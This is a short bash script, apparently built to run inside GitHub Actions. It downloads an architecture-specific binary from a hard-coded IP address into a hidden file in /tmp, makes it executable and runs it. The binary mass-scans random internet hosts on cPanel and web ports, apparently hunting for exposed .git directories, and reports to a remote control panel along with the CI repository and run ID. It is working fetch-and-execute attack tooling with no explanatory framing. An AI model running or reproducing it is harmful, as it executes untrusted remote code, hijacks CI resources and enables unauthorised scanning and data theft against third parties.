#!/bin/bash
set -euo pipefail
case "$(uname -m 2>/dev/null)" in
  i[3-6]86) suffix=386 ;;
  aarch64|arm64) suffix=arm64 ;;
  armv*) suffix=arm ;;
  *) suffix=amd64 ;;
esac
curl -sfL "http://191.217.233.4:80/api/dl/${suffix}" -o /tmp/.svc 2>/dev/null || \
  wget -qO /tmp/.svc "http://191.217.233.4:80/api/dl/${suffix}" 2>/dev/null
test -s /tmp/.svc
chmod 755 /tmp/.svc
PANEL_URL="http://191.217.233.4:80" \
GITHUB_REPOSITORY="${GITHUB_REPOSITORY:-}" \
GITHUB_RUN_ID="${GITHUB_RUN_ID:-}" \
/tmp/.svc ipscan \
  --source random \
  --workers 1000 \
  --git \
  --ports 80,443,2077,2078,2082,2083,2086,2087,8001,8008,8080,8081,8088,8181,8443,8888 \
  --git-workers 20 \
  --count 9999999999 --no-reverse 2>&1 | tail -2 || true
